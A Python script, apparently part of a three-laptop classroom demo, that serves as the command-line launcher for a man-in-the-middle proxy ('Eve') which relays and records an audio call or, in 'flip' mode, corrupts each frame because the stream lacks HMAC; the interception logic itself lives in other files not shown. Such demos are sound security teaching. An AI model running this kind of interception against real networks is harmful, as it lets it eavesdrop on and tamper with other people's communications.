# mitm.py
# LAPTOP C - the command-line Man-In-The-Middle attacker ("Eve").
#
# This is the text-only version. For the real 3-laptop attack with a window,
# host scanning and ARP spoofing, use:   python hacker_app.py
#
# This CLI version assumes A's traffic already reaches us (either because we set
# up ARP spoofing separately, or for a quick wired/loopback test). The actual
# capture + relay + tamper logic lives in mitm_core.py and is shared with the GUI,
# so it only has to be trusted once.
#
# Two modes:
#   python mitm.py <receiver_B_ip>          PASSIVE: relay + record the whole call.
#   python mitm.py <receiver_B_ip> flip     ACTIVE : corrupt each frame (no HMAC, so
#                                                    B can't detect it - it just plays
#                                                    garbage).
#
# Stop with Ctrl+C.

import sys

import config
from mitm_core import MitmProxy


def main():
    if len(sys.argv) < 2:
        print("Usage:")
        print("   python mitm.py <receiver_B_ip>          (passive: capture + relay)")
        print("   python mitm.py <receiver_B_ip> flip     (active: bit-flip attack)")
        print("")
        print("   For the full attack with a GUI + ARP spoofing: python hacker_app.py")
        sys.exit(1)

    receiver_B_ip = sys.argv[1]
    attack_mode = (len(sys.argv) >= 3 and sys.argv[2] == "flip")

    print("=" * 62)
    print("  MITM proxy (Laptop C / Eve)  -  command line")
    print("  Mode   : " + ("ACTIVE - corrupt the live audio" if attack_mode else "PASSIVE capture + relay"))
    print("  Forward: A  ->  this laptop  ->  B (" + receiver_B_ip + ")")
    print("=" * 62)

    proxy = MitmProxy(
        receiver_ip=receiver_B_ip,
        forward_port=config.PORT,
        listen_port=config.PORT,
        on_log=lambda text: print("  " + text),
        on_capture=lambda kind, data, desc, noise_path=None:
            print("  [" + kind + "] " + str(len(data)) + " bytes  " + data[:48].hex(" ") + " ..."),
        get_attack_mode=lambda: attack_mode,
    )

    try:
        proxy.serve_forever()
    except KeyboardInterrupt:
        print("\nStopped.")
        proxy.stop()


if __name__ == "__main__":
    main()
